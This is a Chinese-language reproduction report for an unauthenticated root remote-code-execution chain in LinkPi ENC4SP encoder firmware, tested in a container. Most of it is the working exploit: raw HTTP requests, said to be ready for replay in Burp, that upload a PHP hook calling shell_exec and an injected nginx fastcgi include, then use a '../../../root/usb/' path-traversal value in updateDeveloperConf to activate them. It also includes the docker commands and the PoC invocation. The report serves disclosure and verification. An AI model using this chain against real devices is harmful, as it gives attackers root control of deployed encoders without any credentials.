# VULN-relay-devmode-nginxconf-rce —— LinkPi ENC4SP 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4SP（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:c92cc02435a15bc1ed936258b4dbe3b58d27de881864f90c5a0851dd2d06c33a`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:341-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /<hook>.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/<dir>/{w,n}` 落地 `project.json`、`hook.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /<hook>.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /<hook>.php` 返回 `DEVMODE_<nonce>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`；vendor `/login.php` 不再是 200（`web.conf` 已被 `script.conf` 覆盖）。
  - 写入的 `/usr/nginx/conf/script.conf` 中 `root /link/script/project/../../../root/usb/<dir>/w;` 与 `include /link/script/project/../../../root/usb/<dir>/n/x.conf;` 可见（容器内文件，非 HTTP 判据）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `f4f568746c2a6dabe400fad7103a0a27c25069597ebcfbed1bbd601a091571fb`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm | grep -w nginx`）决定 reload 还是另起 nginx；本容器入口用 `/qemu-aarch64-static` 启动 vendor nginx，进程 comm 是 `qemu-aarch64-st`（不是 `nginx`），`procExists nginx` 为假 → 脚本会尝试另起一个 master 并因 :80 已被占用而失败，注入的 `web.conf` 不生效。真机上 nginx 原生运行（comm=nginx），走 `-s reload` 分支。本轮用 `docker exec` 在容器内把 qemu 复制为 `/hostbin/nginx` 并用它重启同一个 vendor nginx 二进制（comm 变成 `nginx`，二进制/镜像均未改），之后走真机路径。
- 与已交付条目的关系：`CVE-2026-155911` 与 `VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4sp-20260930.zip`（192,648,074 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4sp-20260930.zip`；
  需经代理下载）
  - zip sha256：`53d14788487faccec7b586ba957ed4d9dd9f8d1db6e507928c6f8157264c0e79`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6ad2cae3d37082efa3b9ddf86451de02e683be6f981db2187f6b28371075fe78`（block 4096 × 256000 块，4261 chunks → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `1f30a2769c7fb9e1af0d63ce5f87ff98ca6695cd1034294e1de4e45aab6b954b`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`；macOS 上 chown 被忽略，权限位保留；
    `var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - 厂商二进制核对：`/usr/nginx/sbin/nginx`（sha256
    `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）、`/usr/php/sbin/php-fpm`
    （sha256 `83ea327f8b413e89adaf56e898049f7c2e6c77fc762846b8cee4cb0125756564`）、
    `/link/bin/Monitor`（sha256 前缀 `10509d97f4e315b5`）、`/link/bin/NetManager`（`df85a8eb6d2ada6c`）
    与同批 ENC2V2（SS528V100）20260930 逐字节一致
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4，php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4sp:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:c92cc02435a15bc1ed936258b4dbe3b58d27de881864f90c5a0851dd2d06c33a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /root/usb /usr/nginx/logs /usr/php/run /var/run/dbus`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 nginx / php-fpm 为 UPX 3.94 加壳的 ARM aarch64 静态自解包二进制，在 Apple-silicon Linux/arm64 VM CPU 上
       直接执行会 SIGILL，因此由 `/qemu-aarch64-static`（7.2.22）运行；`/usr/nginx/sbin/nginx` 是
       lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），厂商原二进制
       原样保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 也会跑通
       （`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s）：`/hostbin/busybox nc` 请求 `/login.php`
    并要求响应行 200（不是只看端口；`verify-image.sh` 实测：`/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与同批交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与同批 LinkPi 20260930 固件的差异**（迁移对照用，对比 ENC2V2（SS528V100）、ENC4（SS528V100）与 ENC1）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；rootfs 为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与同批 ENC2V2（SS528V100）20260930、
     ENC4（SS528V100）20260930 **逐字节一致**（`diff -rq` 无差异；`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`，`link/webflex/link/upgrade.php` md5
     `c780e735676a9e0c1e34fc9413516c4f`，`link/webflex/link/ctx/conf.php` md5
     `32755ded0a8eea277b2722957b4c5361`）→ Web/脚本层既有 VULN 根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员（ENC1 的 BusyBox 1.20.2 才允许）；
  4. PHP 8.0.28 / nginx 1.22.1（与同批一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 /
     3516CV610 跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端；
     `VULN-jsonrpc-null-deref-dos` 打 `/RPC6` Monitor（基线 `remote.getState`），
     `VULN-jsonrpc-null-deref-netmanager-dos` 打 `/RPC2` NetManager（基线 `net.getState`）；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PTZ、PortCtrl、Scriptor、TFT、gdb、mqtt、
     rtc、sls、frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC4SP`、model=`ENC4SP`、chip=`SS528V100`，`interfaceV` 为 SDI-1..SDI-4
     （4 路 SDI；`board.json` 中 `SDI-1..4` 走 `chip=fpga`）；`gpio.type`=sysfs、`gpio.name`=`gpio25_1`、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`group.json` type=`ENC4SP`；
     `version.json` sys=`5.4.0 build 20260930`；`/link/config/fac`=`ENC4SP`；
  9. `/link/script/developer`、`/link/script/shell/mk_nginx_dev.sh` 存在 → 开发者模式链
     （`VULN-relay-devmode-nginxconf-rce`）在本机型同样可达；
  10. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
      同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 在容器内把 qemu 复制为 /hostbin/nginx 并用它重启同一个 vendor nginx 二进制（comm 变成 nginx，等价于真机 nginx 原生运行），之后走 mk_nginx_dev.sh 的 `procExists nginx` 真机分支；vendor 二进制与镜像均未改。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4sp_20260930 linkpi-enc4sp:20260930
PORT=$(docker port linkpi_enc4sp_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc4sp_20260930 /hostbin/busybox sh -c 'cp /qemu-aarch64-static /hostbin/nginx; chmod 755 /hostbin/nginx; kill $(cat /usr/nginx/logs/nginx.pid); sleep 1'
docker exec -d linkpi_enc4sp_20260930 /hostbin/busybox sh -c '/hostbin/nginx /usr/nginx/sbin/nginx.bin -p /usr/nginx'
# 等 /login.php 返回 200 后再运行 PoC（此时 ps -eo comm 可见 comm=nginx）
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_3de0410d.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 59 | `POST /link/relay.php` | 200 |  |
| 72 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 86 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 100 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 114 | `POST /link/relay.php` | 200 |  |
| 127 | `GET /hook_3de0410d.php` | 404 |  |
| 140 | `POST /link/relay.php` | 200 |  |
| 153 | `GET /hook_3de0410d.php` | 200 |  |
| 165 | `GET /login.php` | 404 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=7b61232634bacc8df9af24eca54e7b35; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_<hex>.php` → 404

```http
GET /hook_3de0410d.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_2f2b44a2"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e9cf927a944d8fab28fc4e5870ebefbc; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`（再建 `n`，略）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_2f2b44a2", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=dc7bbdb9aae61036a669219549f6fc80; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobef2ae1ca3ca7fd902
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

------vulprobef2ae1ca3ca7fd902
Content-Disposition: form-data; name="path"

dm_2f2b44a2
------vulprobef2ae1ca3ca7fd902
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobef2ae1ca3ca7fd902--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=96d8f2c877693158272618265704c1cb; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 6 步：准备：上传 `hook_<hex>.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobec07ff9380b0fb81c
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

------vulprobec07ff9380b0fb81c
Content-Disposition: form-data; name="path"

dm_2f2b44a2/w
------vulprobec07ff9380b0fb81c
Content-Disposition: form-data; name="file"; filename="hook_3de0410d.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-0a51901795ba440e5d215b19|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobec07ff9380b0fb81c--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=c4c6b963fbcf1d7d136f0e83e5599761; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `x.conf`（nginx include：`location = /hook_<hex>.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_<hex>/w/hook_<hex>.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobeac9459e4238555ac
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

------vulprobeac9459e4238555ac
Content-Disposition: form-data; name="path"

dm_2f2b44a2/n
------vulprobeac9459e4238555ac
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_3de0410d.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_2f2b44a2/w/hook_3de0410d.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobeac9459e4238555ac--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=412c43eee3d4ae9f4c6d65850f4b7928; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_<hex>` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_2f2b44a2", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=41b681f1a5131e68d4ea947f7d659728; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 9 步：对照：只写 `developer.json` 后 `GET /hook_<hex>.php` 仍 404

```http
GET /hook_3de0410d.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 10 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_<hex>/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_2f2b44a2", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5ea3fef30d3799d063baddbfeba088b6; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 11 步：读回：`GET /hook_<hex>.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_3de0410d.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-0a51901795ba440e5d215b19|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 12 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0a51901795ba440e5d215b19
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `f4f568746c2a6dabe400fad7103a0a27c25069597ebcfbed1bbd601a091571fb`
- nonce：`RV-0a51901795ba440e5d215b19`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57867`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_3de0410d.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_2f2b44a2/{w,n} unauthenticated: HTTP 200 /dm_2f2b44a2:success,dm_2f2b44a2/w:success,dm_2f2b44a2/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_2f2b44a2/project.json:success,dm_2f2b44a2/w/hook_3de0410d.php:success,dm_2f2b44a2/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_3de0410d.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_3de0410d.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-0a51901795ba440e5d215b19/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同源交付（relay 未认证派发器与 sink 词表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（341-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 同根因已交付机型（UVC2）：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
